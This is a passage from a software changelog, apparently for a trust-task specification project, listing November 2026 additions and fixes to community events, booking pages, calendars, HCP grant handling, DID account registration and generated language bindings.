  - New versions `vtc/booking/pages/create`, `update`, `show`, `list` 0.2: create takes `team` (`teamInvalid`); update invites and removes hosts (`notTeam`, `teamInvalid`), owner only; show and list answer the team, the hosts' view to every host, a booker the mode and a collective page's accepted hosts only.
  - New tasks `vtc/booking/pages/hosts/accept/0.1` and `vtc/booking/pages/hosts/leave/0.1` (`ownerCannotLeave`): a host leaving has their round-robin bookings moved to another free host or cancelled, and leaves collective bookings.
  - In place, prose only: slots/list, bookings/book, reschedule, cancel, list, busy/put, pages/delete and pages/show and list 0.1 speak of a page's hosts; pages/show and list 0.1 do not answer a team page, which 0.1's page cannot describe. The events 0.5 `parties` audience names the booking's hosts and booker.

  Action items in the calendar (VTI-CAL-024). `vta/calendar/list/0.3` with `vta/calendar/_shared/0.3`: an entry may be an action item a meeting gave the principal (`actionItem`, `VtaCalendarActionItem`), read from its community with vtc/events/meeting/actions/list as the member and shown at its due date. A 0.2 entry could not carry one.

  No prebuilt Rust module is added.

- **vta**: Declare vta/events notFound; hosted events in the calendar (#1431)

Declare `vta/events/<task>:notFound` in the sixteen vta/events/* 0.1 specs
  whose prose required it, as tt-tf #1429 did for vtc/events/*: none declared
  the code, so a conforming VTA could not send it. The declared lists grow
  additively; the prose names the declared code.

  Add vta/calendar/list/0.2 over vta/calendar/_shared/0.2: a calendar entry
  is held by a community (`community`) or by a person (`host`, Events Hosted
  by a Person), exactly one of them, and an event the principal hosts is a
  `mine` entry marked `hosting` (VTI-CAL-025). A 0.1 entry required
  `community`, so it could carry neither an event the principal hosts nor one
  a person invited them to (VTI-PEV-030). No other calendar task changes.

  No prebuilt Rust module is added.



### Fixed

- **vta/pcs**: Member/enrol-accept 0.2 states its class label as one of two, not any of two (#1446)

The response's classes items were anyOf an event class label and a
  feedback form's class label. typify renders anyOf as a struct of
  optional flattened subtypes, which a bare string cannot deserialize
  into, so a conforming Rust consumer could not produce or read any 0.2
  answer — the period's classes included. The two patterns are disjoint
  (member/, group/, feedback/), so oneOf states the same constraint and
  generates an untagged enum. Unreleased draft: edited in place.

- Invited/respond answers the invitee's view; every bundle generates a Rust module (#1445)

* fix: invited/respond answers the invitee's view; every bundle generates a Rust module

  vta/events/invited/respond/0.1 (unreleased; prose only): Processing item 4
  answers `event` as the invitee's view read with vta/events/invitee/show for
  the request, with the reply's registration laid over it - never from the
  host's reply alone, which states only a receipt's summary of the event
  (VTI-PEV-037, dtgwg-vti-spec #165). Found implementing VTI #2909.

- **vta/pcs**: Member/attest 0.2 states its form-or-event choice in prose, not if/then (#1443)

#1441 made `event` or `form` required by operation with an
  if/then/else in the payload schema. The Rust generator consumers use
  (typify, through trust-tasks-build) refuses if/then/else outright, so
  every Rust project that pins vta/pcs/member/attest/0.2 stopped
  building.

  Both members stay optional in the schema; Processing item 1 now
  requires the consumer to refuse with `operationInvalid` a
  `feedbackAnswer` without `form` and any other operation without
  `event`. The two invalid examples that exercised the conditional
  are removed. 0.2 is unreleased, so the edit is in place.

- **vtc/booking**: Tell a team page's invitee by a bookingHost notification (#1435)

`vtc/booking/pages/create` 0.2 item 7 promised to tell each invitee
  "as the community notifies a member", but no notification kind carried a
  hosting invitation, so the promise named nothing a community could send.
  The VTI specification now registers the kind `bookingHost`
  (trustoverip/dtgwg-vti-spec#154: VTI-NTF-069, VTI-BKG-068 – 069).

  Prose only, in place on these drafts; no schema, error code or binding
  changes. Registering a notification kind needs no new version of any task
  (VTI-NTF-010): the notification schema fixes only the form of a kind's
  name, and nothing enumerates kinds.

  - pages/create 0.2 item 7: the invitee is told by a `bookingHost`
    notification addressed to their membership identifier, naming the
    community, the `pageId` and vtc/booking/pages/show, carrying nothing
    else of the page.
  - pages/update 0.2 item 7 (new): notify each member `invite` names; withdraw
    the notification of each invitee `removeHosts` names before accepting.
  - pages/delete 0.1 item 4 (new): withdraw every unaccepted invitee's
    notification.
  - pages/hosts/accept 0.1 item 5 and pages/hosts/leave 0.1 item 4 (new):
    withdraw nothing; the notification lapses on the member's own request.

- **vtc/booking**: Declare notFound where the specifications require it (#1433)

Twenty-two vtc/booking, vtc/badges, vtc/networks and vta/webvh/servers spec versions require in their prose that a missing or unseeable item be answered `notFound`, but none declared that code in its errorCodes, and the framework has no standard notFound code, so a conforming implementation had no lawful code to send. Each now declares `<task>:notFound` with its meaning, in place (an additive errorCodes change), the prose names the declared code, and the vtc/badges/show and vtc/badges/mine/hide examples use it instead of a bare "notFound". The same fix tt-tf #1429 made for vtc/events and #1431 for vta/events.



### Specifications

- **hcp**: An ended grant-request thread stays ended while the provider keeps its record (#1436)

Rule 6 said an ended thread is never reopened and never put to the person
  again, but it only asks the provider to keep the thread's record for as long
  as it would accept a resubmission. A provider cannot keep every ended thread
  forever: once it drops the record, a document on that thread is a new
  request. Question 39 and its status line say the same.

- **hcp**: Standing.confirmed follows the confirmation record, never person-declared alone (#1422)

* spec(hcp): standing.confirmed follows the confirmation record, not person-declared

  HCP 2.0-draft-3 7.4 sets a disclosure's standing.confirmed to true only
  "where the most recent confirmation record on the version disclosed is
  confirmed" (3.8), and 3.8 says consumers "MUST determine standing from
  assurance and confirmation records, not from declarationType alone". HCP's
  own 9.4.2 example discloses a person-declared, authenticated entry with
  confirmed: false.

  The hcp/entries/query and hcp/entries/get examples showed confirmed: true
  for person-declared entries with no confirmation record. Show them as
  confirmed: false, and say in the Response prose when confirmed is true.
  The Disclosure schema already carried 7.4's rule; no schema changes, so
  the generated libraries do not change.

- **hcp**: Questions 57-59 follow-up: a per-client notice caveat and a 24-hour bound, one relevance method per provider, HCP 14.8 (#1408)

* spec(hcp): questions 57-59 follow-up: a per-client notice caveat and a 24-hour bound, one relevance method per provider, HCP 14.8

  Question 59: the disclosure summary's `notification` is per client and covers
  only the client's most recent notice, and a client holding no entries disclosed
  under a revoked grant is never notified. An app now reads `none` as "nothing to
  tell" where the revoked grant is absent from the client's `grants`, and reads
  `delivered` as this grant's notice only where `usableUntil` is at or after the
  revoke. Retries run for up to 24 hours (question 16); HCP 9.9 sets only a
  minimum. `hcp/disclosures/summary` states the same.

  Question 58: a provider with no HCP discovery document uses one relevance
  method for every query it answers, under every grant, as HCP 7.3's single
  declaration reads, and the question cross-refers questions 36 and 48.
  `hcp/entries/query` states the same.

  Question 57(b) cites HCP 14.8: a revoked or suspended supporting credential
  does not change the entry's status, so the entry stays disclosable; what stays
  open is whether HCP 16.2 applies at ingest only.

  Prose only: no schema or front matter changes, so the generated libraries and
  the registry bundles are unchanged.

## 0.31.13 — 2026-11-29


### Added

- **vtc/events**: A booking's parties as an event audience; a persona accepts its event-room offer (#1430)

Adds vtc/events/_shared/0.5 with the audience scope `parties` appended (VTI-BKG-050): an event a booking made admits its parties alone, the page's host and the booker. Before it, such an event had no truthful audience to answer and read as open to every member. New vtc/events/show/0.5 and vtc/events/list/0.5 answer it; create and update keep 0.4, so no request can name it.

  Clarifies vtc/rooms/offers/accept/0.1 and vtc/rooms/offers/list/0.1 – 0.4: a member acting by a persona whose event-room entry still stands (vtc/events/attachments/enter, VTI-EVT-246) counts as an active member for its own offer, so it is not refused `notAMember` for that reason alone. Prose only.

- **vtc**: Entering an opt-in room and posting to an anonymous event's board (#1428)

Adds five draft tasks for VTI-EVT-246 and VTI-EVT-252:

  - vtc/events/attachments/enter/0.1 and leave/0.1: a registrant who is going on a hidden roster enters an opt-in room by their own signed request, signing as the identifier they registered by (a persona signs as itself), and naming the digest of the disclosure shown. The community offers admission, accepted with the registrant's own key material through vtc/rooms/offers/accept, and owes its removal when the entry no longer stands.
  - vtc/boards/anonymous/propose/0.1, note/0.1 and withdraw/0.1: on a board whose audience is an anonymous event, a post carries a fresh attestation to the event's identity whose tag a going registration holds, signed by a one-time key. The tag is kept only for the board's limits and author-only withdrawal and is never shown; the post is shown with an Author that has no member.

  No prebuilt Rust module. Bindings regenerated for TS, Go and Dart.

- **vtc/events**: The roster names a persona by its identifier (#1426)
- **rs,ts,go,dart**: Let a handler keep its response out of the replay record (#1423)

* feat(rs,ts,go,dart): let a handler keep its response out of the replay record

  A handler can now withhold its response from the SPEC §7.2 item 11
  record. The id stays recorded as executed, so a duplicate is never
  executed twice; only the response body is not stored. A duplicate of
  such a document is handed back to the handler as a re-delivery, with an
  explicit signal, instead of being answered from a stored response. This
  is what hcp/grants/request 0.1 needs: the provider keeps the access
  token in no record and answers a re-delivered request with a newly
  issued token. Opt-in per response; nothing changes for other handlers.

  - Rust: Delivery::current() in the handler (withhold_response,
    is_redelivery); ReplayGuard::record_withheld (default: record no
    response); ReplayVerdict::Withheld.
  - TypeScript: parties.delivery (withholdResponse, redelivery);
    optional ReplayGuard.recordWithheld; duplicate verdict withheld flag.
  - Go: trusttasks.DeliveryFrom(ctx) (WithholdResponse, Redelivery);
    optional WithholdingReplayGuard; ReplayVerdict.Withheld.
  - Dart: Delivery.current, a zone value (withholdResponse,
    isRedelivery); optional WithholdingReplayGuard; Duplicate.withheld.

  A guard without the new method stores no response either and absorbs
  the duplicate in silence. Shared vectors in
  fixtures/consume/withheld-response.json; docs/runtime-parity.md row.

- **vta/events**: Events hosted by a person (phase 8) (#1424)

The vta/events/*/0.1 family for VTI-PEV-001 – 043: events a VTA holds for
  its principal outside any community, under a persona identifier (the host).

  Principal side: create, update, publish, cancel, delete, list, show,
  invitations/send, invitations/revoke, registrations/list,
  registrations/decide. Invitee side, under vta/events/invitee/: show,
  register, withdraw, access/show, mine/list — proof REQUIRED, accepted only
  from an invited identifier, charged to the without-standing budget.

  Reuses vtc/events/_shared/0.4 for When, RegistrationSettings,
  AccessDetails, RegistrationStatus, EventRef; vta/events/_shared/0.1 adds
  VtaEvent* defs (roster is visible|hidden only). Bindings regenerated for
  all four libraries; no prebuilt Rust module.



### Fixed

- **vtc/events**: Declare notFound where the specifications require it (#1429)

Sixty-nine vtc/events/* specification versions told a community to answer
  `notFound` for an event, calendar, registration or poll the caller may not
  see, but none declared it and the framework has no standard notFound code, so a
  conforming community could not send it. Each now declares
  `vtc/events/<task>:notFound` (an additive, in-place change check-published-schemas
  allows: declared errorCodes may grow), its prose names the declared code, and the
  vtc/events/show examples answer it in its declared form.

## 0.31.12 — 2026-11-28


### Added

- **vtc/events**: Event rooms, boards, meetings and polls (phase 6) (#1420)

Twenty new draft tasks (0.1) under vtc/events, for VTI-EVT-240 – 282:

  - attachments/{add,remove,list}: a community room bound to the event's
    roster (visible rosters only; `admits: goingAndMaybe` only there), an
    opt-in room with a disclosure on a hidden roster, a board whose audience
    is the event, a community election, or a material released to each
    registrant who is going, as access details are.
  - meeting/show, meeting/agenda/update, meeting/roles/{appoint,remove}
    (chair, secretary — grants, as hosts are), meeting/quorum/{set,show}
    (count or percentage of the roster or of a role; counted from the
    check-ins), meeting/motions/open (a community election through the
    registrar, roll `listed` = members present at opening, refused unless
    quorum is met; board ElectionTemplate, so never binding),
    meeting/minutes/{record,approve}, meeting/actions/{add,update,list}
    (`assignedToMe` is what a member's VTA reads for its calendar).
  - polls/{create,show,answer,close}: candidate times answered yes / if need
    be / no, a voters setting fixed at creation (visible, hostsOnly, hidden),
    closed optionally into a draft event.
  - publication/set: mark a calendar or an event public for the website's
    schema.org Event data and the public calendar feed (read without a task).

  Shared definitions in new sub-family folders (meeting/_shared/0.1,
  polls/_shared/0.1, attachments/_shared/0.1), so no event shape changes.

  An event as a board's audience arrives with vtc/boards/_shared/0.2
  (BoardAudience gains `{kind: "event", eventId}`; ElectionTemplate's roll
  text says how an event board's elections are enfranchised), carried by
  vtc/boards/{create,update,show,list}/0.2 — the four tasks whose payload or
  response carries BoardAudience - otherwise identical to 0.1. Boards 0.1 is
  untouched, so the released TypeScript union is not widened.
  attachments/add and attachments/_shared name boards 0.2. The 0.2 versions
  declare the bounds the 0.1 baseline exempted (auditors, show's `state`),
  so those two allowlist entries go; facilitators/list 0.1 keeps naming
  show/0.1 under a stale-reference exception.

  All four libraries regenerated; no prebuilt Rust module for the new
  versions.

- **vtc/booking**: Booking pages — book a meeting with me (phase 7) (#1419)

New family vtc/booking/*/0.1 (VTI Community Booking Pages, VTI-BKG-001 – 053):
  pages/{create,update,delete,show,list}, slots/list, bookings/{book,reschedule,cancel,list}
  and busy/put, over _shared/0.1/booking.schema.json.

  A booking is an unlisted meeting event (vtc/events/*): the book/reschedule replies
  carry the event reference and registration as the receipt. Tiers (members, known,
  guests) are proven by membership, a partner presentation or a relationship, never
  asserted — no request carries a tier. busy/put takes merged, quarter-hour intervals
  at most ninety days ahead from the host's own agent (VTI-CAL-060/061) and replaces
  the last supply; no response ever says why a slot is not offered.

  Its own family rather than vtc/events/booking-pages/*: a page is not an event and
  has its own lifecycle, authority (the host alone) and tiers; only bookings become
  events. Consumer-side only — no prebuilt Rust module (#1411). TS, Go and Dart
  bindings regenerated.

- **vtc/events**: Check tickets at the door (#1418)
- **vtc/events**: Recurring series, anonymous and persona registration (phase 5) (#1417)

Implements VTI-EVT-190 – 198 (series), 210 – 218 (anonymous registration on
  the predicate credential system) and 230 – 232 (persona registration).

- **vtc/events**: Check-in, tickets, guests, attendance, event identity (phase 4) (#1413)

VTI-EVT-140 - 186 (trustoverip/dtgwg-vti-spec#130).

  - _shared/0.3: the 0.2 shapes plus EventIdentity, EventGuestAdmission,
    EventSelfCheckIn, EventRegistrantKind, EventCheckInMethod,
    EventDoorChallengeValue, EventCheckIn, EventAttendanceTally; the Event
    gains identity, guests, tickets, countsAttendance, attendanceBadge;
    the Calendar gains selfCheckIn and countsAttendance; an invitation
    link may be forGuests.
  - 0.3 of create (identity, with noKeyHolder / keyHolderUnavailable,
    badgeNotFound), update, show, list, publish, cancel; 0.2 of
    calendars/create, update, list; invitations/links/create 0.2
    (forGuests, guestsNotAdmitted).
  - New 0.1: checkin/challenge, checkin/record, checkin/list,
    tickets/show, attendance/show, guests/register, guests/withdraw.
  - groups/_shared/0.1 RuleCondition: eventsAttended appended to the
    fact enum, with optional calendarId and withinDays (additive).

  New versions are consumer-side only (no prebuilt Rust module, #1411).
  Bindings regenerated for Rust, TypeScript, Go and Dart.

- **vta**: Vta/hosting-account/get/0.1 — a VTA's principal reads its self-registered hosting account (#1410)

A VTA that self-registered its DID with a third-party DID hosting service
  (did-management/account/register) keeps the account alive itself; this task
  carries what it knows about that account — the host's lifecycle state and
  dates as last reported, renewal time, the last expiry notice, the last error
  reaching the host — to the principal that can act on it. refresh reads the
  account from the host with account/status (no activity); it never renews.

  Bindings regenerated (Rust, TS, Go, Dart).

- **vta/calendar**: The member's calendar across communities (#1409)

vta/calendar/*/0.1 (13 tasks) for the VTI The Member's Calendar chapter
  (VTI-CAL-001 - 071, dtgwg-vti-spec #128): list (the agenda across the
  contexts the caller has standing in, mine and notified tiers), sync
  (read each community's vtc/events/mine/list as the member), settings
  show/update (sync per context, default reminders, quiet hours),
  alerts set/clear (per-event reminders), feeds create/list/revoke
  (iCalendar subscriptions; the address returned once), export (ICS and
  receipts), receipts list/deposit (the communities' signed replies kept
  as received), busy/share (coarse busy times to a booking page).

  Shared definitions are prefixed VtaCalendar (the events family already
  has Calendar and CalendarId). Bindings regenerated for Rust, TypeScript,
  Go and Dart.

- **vtc/events**: Publish/cancel 0.2, withdraw by presentation, invitation revoke (#1407)

Closes three gaps OpenVTC VTI's phase-2 implementation reported
  (OpenVTC/verifiable-trust-infrastructure#2846):

  - vtc/events/publish/0.2 and cancel/0.2 answer the _shared/0.2 Event
    (invite mode, membersMayInvite, audience.partners), as create/update
    0.2 do; their requests are 0.1's.
  - registrations/withdraw/0.2 gains an optional presentation, in place
    (an additive optional member): a partner community's member withdraws
    the registration they made as one (VTI-EVT-037, VTI-EVT-135), verified
    as register/0.2 verifies it.
  - vtc/events/invitations/revoke/0.1: a host revokes an invitation
    (VTI-EVT-103); its notification is withdrawn, it no longer puts the
    member in the audience, and a registration the member made stands.
    Codes: invitationNotFound, alreadyRevoked.

  Stale references to cancel/0.1 rewritten. Bindings regenerated for
  Rust, TypeScript, Go and Dart.

- **did-management/account**: Self-registration of hosted DIDs, with invites, liveness and expiry notices (#1405)

* feat(did-management/account): self-registration of hosted DIDs, with invites, liveness and expiry notices

  Adds the did-management/account family, for a party with no account on a
  DID hosting service (an agent that minted its own DID before it had
  anywhere to publish it):

  - account/register/0.1: register a self-certifying did:webvh. Identity
    comes from the log itself (the proof is checked against the document the
    log implies, never a network resolution); entitlement from an operator
    invite or a trust community's signed voucher.
  - account/renew/0.1, account/status/0.1: the holder keeps its account alive
    and reads where it stands in the inactivity lifecycle.
  - account/expiry-notice/0.1: the service warns the holder before its DIDs
    are disabled, at disablement, and before purge.
  - account/invite/{issue,list,revoke}/0.1: operator invites (token + claim
    code, single use, stored hashed).
  - server/info/0.2 (extends 0.1): publishes each domain's self-registration
    terms, which a registrant must read before minting, since the path is
    fixed into the DID.
  - did-management/_shared/0.4: HostingAccount and AccountInvite.

  Bindings regenerated for Rust, TypeScript, Go and Dart.

- **vtc/events**: Invitations, opt-outs, announcements (phase 2) (#1406)

VTI Community Events phase 2 (VTI-EVT-100 - 135, dtgwg-vti-spec #126).

  New 0.1 tasks: invitations/send, invitations/list, invitations/respond,
  invitations/links/create, invitations/links/revoke,
  invitations/links/redeem, optouts/set, optouts/list,
  announcements/send, announcements/list.

  0.2 of create, update (invite: none | notify | expect,
  membersMayInvite, audience.partners, partnerInvalid), show and
  registrations/register (a partner member's MembershipPresentation),
  registrations/list (othersGoing in the roster view), and list,
  mine/list, registrations/withdraw, decide, remove (the 0.2 Event and
  Registration). _shared/0.2: EventInviteMode, EventInvitation(+Id,
  Inviter, Answer), EventInvitationLink(+Id), EventOptOut(+Scope),
  EventAnnouncement(+Id), MembershipPresentation, PartnerDid;
  Registration names a partner's member by registrantDid.

  Bindings regenerated for Rust, TypeScript, Go and Dart.

- **vtc/events**: Community events and calendars, phase 1 (#1402)

* feat(vtc/events): community events and calendars, phase 1 (21 tasks)

  vtc/events/*/0.1, the VTI Community Events chapter (VTI-EVT-001 - 095,
  dtgwg-vti-spec #125): calendars (create, update, list), events (create,
  update, publish, cancel, delete, show, list), the member's own events
  (mine/list), access details released to registrants who are going
  (access/show), registrations (register, withdraw, list, decide, remove),
  hosts by appointment (appoint, remove, list), and reports.

  Time is JSCalendar's: local start, IANA time zone, duration. The roster
  setting (visible | hidden) is fixed at publish and recorded on each
  registration; register and withdraw answer the registrant's receipt.
  Reminder offsets are integer minutes; the community never sends a
  reminder itself (VTI-EVT-040).

  Bindings regenerated for Rust, TypeScript, Go and Dart.



### Specifications

- **process-attestation**: Link the CPoE drafts and the process-proof assertion the profile names (#1414)

* spec(process-attestation): link the CPoE drafts and the process-proof assertion the profile names

- **vtc/events**: EventRef carries suggested reminders and the place summary (#1415)

EventRef (_shared/0.2 and 0.3) gains two optional members, in place as a
  released version may: suggestedReminderMinutes and placeSummary. The
  member's VTA reads its events only through mine/list (VTI-CAL-011/021),
  so without them it cannot fire the hosts' suggested reminders
  (VTI-CAL-041) or put the coarse place in a titlesAndPlaces feed.
  mine/list/0.2 item 4 now says it carries them where the event has them.
  Never an address: placeSummary stays the coarse hint (VTI-EVT-062).

## 0.31.11 — 2026-11-27


### Fixed

- **rs,go,dart**: Validate the payload as received on the typed consume paths (#1398)

* test(rs): show generated payload types losing member presence on a round trip

  An optional array decodes [] as absent and re-encodes it absent; an
  optional nullable member decodes null as absent (acl/update 0.3's
  "label: null clears it" becomes "leave it unchanged"); an optional
  {"type": "null"} member is written back as null when absent. The
  trust-tasks-rs tests round-trip acl/show 0.3 and acl/update 0.3; the
  trust-tasks-build tests pin the field shapes on a fixture module. Both
  fail until the generator keeps presence.



### Specifications

- **hcp**: A re-delivered grant request gets a new token; questions 58 and 59 for the HCP editors (#1401)

* spec(hcp): a re-delivered or resubmitted grant request gets a new token, and the TSP references name binding 0.3

  hcp/grants/request 0.1 told the provider both to answer a re-delivered request with
  what the first delivery was answered with and to keep the access token in no record of
  the exchange; after a response that carried a token it could not do both. SPEC §7.2 item
  11 asks only that the document is not executed twice. A re-delivered copy of an answered
  request is now answered as a resubmission within the hour is: the same grant with a newly
  issued token, and a resubmission no longer MAY repeat the token it sent.

  hcp/grants/request and hcp/grants/revoked cite TSP binding 0.3 §6 (the text is unchanged
  from 0.2). QUESTIONS.md question 39 and its status line are reworded to match.

## 0.31.10 — 2026-11-27


### Added

- **build**: Declare the rules a payload schema does not check (uncheckedRules) and check the declarations (#1381)

* feat(hcp): carry HCP 2.0-draft-3 query, grant revoke and revocation notice as Trust Tasks

  Add the hcp/* protocol family (SPEC §9.4) with three draft 0.1 specs
  targeting framework 0.6.0, each carrying one Human Context Protocol
  2.0-draft-3 operation:

  - hcp/entries/query: Query (HCP 5.2.1). The HCP access token travels
    opaquely in `accessToken`; the result's `timestamp` is renamed
    `respondedAt`; `categories` gets a framework bound of 256.
  - hcp/grants/revoke: Revoke grant (HCP 6.2, 9.2), destructive and acting
    for the Authorizing Principal, with an empty response for HCP's 204.
  - hcp/grants/revoked: the revocation notice (HCP 6.2.3, 9.9). The SET
    claims map to the envelope, and an empty response carries RFC 8935's
    202. The notice is signed with a provider VID key that the provider's
    JWKS must also publish.

  HCP's invalid-token condition maps to the family code hcp:invalidToken.
  Shared shapes (common, context entry, disclosure, directive) live in
  specs/hcp/_shared/0.1. They were written from the CC BY 4.0 HCP text,
  with attribution, not copied from HCP's schema files. HCP's kebab-case
  enum values are allowlisted as external.

- **hcp**: Add the hcp/* specifications, carrying the Human Context Protocol (HCP 2.0-draft-3) as Trust Tasks (#1380)

* feat(hcp): carry HCP 2.0-draft-3 query, grant revoke and revocation notice as Trust Tasks

  Add the hcp/* protocol family (SPEC §9.4) with three draft 0.1 specs
  targeting framework 0.6.0, each carrying one Human Context Protocol
  2.0-draft-3 operation:

  - hcp/entries/query: Query (HCP 5.2.1). The HCP access token travels
    opaquely in `accessToken`; the result's `timestamp` is renamed
    `respondedAt`; `categories` gets a framework bound of 256.
  - hcp/grants/revoke: Revoke grant (HCP 6.2, 9.2), destructive and acting
    for the Authorizing Principal, with an empty response for HCP's 204.
  - hcp/grants/revoked: the revocation notice (HCP 6.2.3, 9.9). The SET
    claims map to the envelope, and an empty response carries RFC 8935's
    202. The notice is signed with a provider VID key that the provider's
    JWKS must also publish.

  HCP's invalid-token condition maps to the family code hcp:invalidToken.
  Shared shapes (common, context entry, disclosure, directive) live in
  specs/hcp/_shared/0.1. They were written from the CC BY 4.0 HCP text,
  with attribution, not copied from HCP's schema files. HCP's kebab-case
  enum values are allowlisted as external.



### Specifications

- **auth/oob**: DeviceEnrol: a client asks for scoped, long-lived access to a person's VTA, approved from their wallet (#1386)

* spec(auth/oob): copy the versions deviceEnrol changes, unchanged

  _shared 0.1 to 0.2, request 0.2 to 0.3, claim 0.2 to 0.3, identify 0.1
  to 0.2, prove 0.3 to 0.4, grant 0.3 to 0.4, respond 0.3 to 0.4 and
  redeem 0.2 to 0.3, copied byte for byte so the next commit shows only
  what the new versions change. The copies still carry their old version
  numbers and $ids; this commit does not build on its own.

- **vtc/directory/query**: 0.2 answers the member's directory entry (#1383)

* spec(vtc/directory/query): 0.2 answers the member's directory entry

  A caller that meets a member by their DID (the author of a record in a data
  room, the signer of a document) can read their projection with
  vtc/directory/query, but every other directory read is addressed by entry:
  the member's picture (images/get), their entry with shared groups
  (entries/show), and the card a member surface opens. Without the entry
  identifier such a caller can name the member but not show their picture or
  open their card.

  0.2 = 0.1 + a required `entryId` (directory-card `EntryId`) on every answer,
  never on a notFound or in a refusal's details. The notFound rule is now
  stated normatively: an answer is given only where the projection shows the
  caller the member's DID, to the member themselves, or to an administrator,
  so the identifier links the named DID only to an entry that caller could
  already open; Security & Privacy says so. Targets framework 0.6.0.

  All four libraries regenerated.

## 0.31.9 — 2026-11-25


### Specifications

- **vtc/rooms/community**: An administrator sets a community room's record members (#1373)

A community-owned room's profile is written by the community with its label
  and description only, so a room meant as a conversation started with no record
  members, and turning replies and reactions on took a member holding `curate`,
  which most of a community room's members do not hold. The community holds
  `admin` in every room it owns but had no task to set them.

  - create/0.6: optional `recordMembers`, written into the room's profile with
    its label and description; absent is none, as in 0.5. The response carries
    what was recorded.
  - update/0.5: optional `recordMembers` (the whole set) or
    `removeRecordMembers: true`, mutually exclusive; either re-writes the
    profile. Absent, the profile's record members are carried over as before.
  - get/0.6: optional `recordMembers`, as the community last wrote or read back
    the profile.
  - vtc/_shared/0.5: `RoomRecordMembers`, the constraints of
    `RoomProfile.recordMembers`.

  An administrator's surface may offer them as one choice (replies and
  reactions: kind, inReplyTo, writtenAt) and may start it on for a new room;
  the request it sends is still the administrator's explicit choice. Other
  draft specs now point at the new versions. All four libraries regenerated.

## 0.31.8 — 2026-11-25


### Specifications

- **vta/dids**: A step-up hold is a next step, never an error (vta/dids next versions) (#1360)

SPEC §8.6 requires a held task to be answered with trust-task-next-step,
  never an error response. Ruling 1 on trustoverip/dtgwg-trust-tasks-spec#36
  (reading (a)) confirmed that inline step-up delivery in an error response
  was not an intended exception. auth/step-up/approve-request/0.6, which this
  builds on, landed in #1362.

  - vta/dids create 1.2, keys/add 1.1, keys/retire 1.1, keys/revoke 1.1,
    keys/rotate 1.1, recover 1.2, update 1.1, upgrade 1.1: drop
    vta/dids:stepUpRequired. A request with a previewId that is held for a
    step-up is answered with a next step naming approve-response, its hint
    an approve-request/0.6 payload bound to the previewId as before. A
    request with no previewId is answered with a next step naming the task
    itself (continuation: proceed), its hint the dry-run #response carrying
    the stored preview. keys/rotate, recover and upgrade declare the maxItems
    their baselined request arrays lacked.

  Earlier versions stay published and are superseded by the new ones.
  Bindings regenerated for all four languages.

## 0.31.7 — 2026-11-25


### Specifications

- **auth/step-up**: Approve-request 0.6 — a step-up hold is a next step, never an error (#1362)

Implements ruling 1, reading (a), on trustoverip/dtgwg-trust-tasks-spec#36
  for the step-up request itself. Split out of #1360 so it can land while the
  trust-tasks-rs crate is near crates.io's upload limit.

  - `auth/step-up/approve-request/0.6` (`extends: "0.5"`): inline delivery is a
    `trust-task-next-step` whose `expects` entry names
    `auth/step-up/approve-response/0.7` and carries this payload as its `hint`;
    after approval is recorded the producer re-sends the operation
    (`continuation: resubmit`). Delivery in an error response is forbidden. The
    schema is unchanged.
  - The schema-bounds `accepts` baseline moves from 0.5 to 0.6: a version that
    extends 0.5 cannot narrow a bound, and `uniqueItems` over a three-value enum
    already caps it at 3.
  - `auth/oob/redeem/0.1` is `status: retired`, `supersededBy:
    auth/oob/redeem/0.2`.

  The new `vta/dids` versions from #1360 follow once the crate is smaller.
  Libraries regenerated.

## 0.31.6 — 2026-11-25


### Specifications

- **credential-exchange/present**: 0.2 — OID4VP keyed vp_token, either Data Integrity nonce placement (#1359)

`credential-exchange/present/0.2` settles the two readings #1358 found in 0.1.

  - `vp_token` is the OID4VP 1.0 DCQL response (§8.1): an object keyed by
    credential query `id`, each value an array of one or more presentations
    (SD-JWT-VC string or Data Integrity VP object). A bare SD-JWT-VC string is
    still accepted for compatibility; producers send the keyed form.
  - Data Integrity nonce and audience: a consumer MUST accept them as the holder
    proof's `challenge`/`domain` (OID4VP §14.1.2) or as the signed presentation's
    own `nonce`/`domain`; where both are stated they MUST agree, and a
    presentation stating neither is refused. Producers SHOULD use the proof's
    members. "The proof's `nonce`" in 0.1 was a wording slip for `challenge`.
  - Worked SD-JWT-VC and Data Integrity examples (the latter using
    `proof.challenge`/`proof.domain`).

  0.1 stays published and is superseded by 0.2 (the libraries deprecate it).

  `vtc/directory/card/present/0.1` takes the same placement rule in place: it is
  a draft whose wire shape does not change (only the presentation member's
  description), which SPEC §5.2 allows within a draft version, as #831 did for
  the same sentence.

  Prose links to present/0.1 in other specs move to 0.2 (fix-stale-references).
  Libraries regenerated.

## 0.31.5 — 2026-11-24


### Specifications

- **vtc,vetting**: A community's correlation scope is directed or public, and its profile declares it (#1356)

DTG Credentials Working Draft 0.7.0 makes a community's own correlation
  scope `directed` at minimum and `public` where the community is open to
  outsiders; it is no longer always `public`.

  - vtc/_shared/0.1 community: CommunityProfile and CommunityProfileView
    gain an optional `correlationScope` (`directed` | `public`), the
    `issuerScope` the community's credentials carry. Absent, implementations
    issue `public`, as before.
  - vtc/community/profile/update 0.1 accepts it (and refuses `pairwise`);
    profile/show 0.1 returns it through the shared view.
  - vetting/request 0.1, vtc/join-requests/decide 0.1, vtc/endorsements/issue
    0.1, vtc/vetting/vetters/grant 0.1, vtc/members/{credentials,rotate,renew}
    0.1, vtc/members/personhood/{assert 0.2,revoke 0.1} and the shared
    endorsement schema: the community-issued credential's `issuerScope` is
    `directed` or `public`, not `public` only.

  All changes are in place: an optional member and descriptions/prose on
  draft versions, which CONTRIBUTING-SPECS allows for a released version
  (check-published-schemas: additive only).

## 0.31.4 — 2026-11-24


### Fixed

- **build,rs,ts,ts-gen,go,dart**: Keep the free-standing $defs a specification declares in the request schema constant (#1353)

#1243 pruned every root $defs entry the request root does not reach. That also
  dropped definitions a specification declares for clients and references from
  nowhere, such as vtc/storage/credentials/set's SealedCredentialCleartext, which
  travels only inside a seal. VTI reads it, and the OpenAPI components its console
  uses, out of PAYLOAD_SCHEMA, and so stayed on trust-tasks-build 0.1.

  The request constant now also keeps each free-standing definition (one other
  than Response that no #/$defs/<name> reference anywhere in the schema names)
  and what it references. A shared definition spliced in from another document is
  always referenced, so it is still pruned when only the response uses it. The
  response document keeps only what it reaches.

  Applied in all seven generator copies and re-derived in check-bundles from
  defOrigins; regenerated, five specifications change in all four languages.

## 0.31.3 — 2026-11-19


### Specifications

- **vtc/rooms/community**: A community-owned room states and changes its signal delay (create 0.5, update 0.4, get 0.5) (#1336)

A room a member owns states its signal delay at rooms/create 0.3 and its
  administrators change it at the host with rooms/signal-delay/set 0.1. A
  room the community owns could do neither: the community is both the
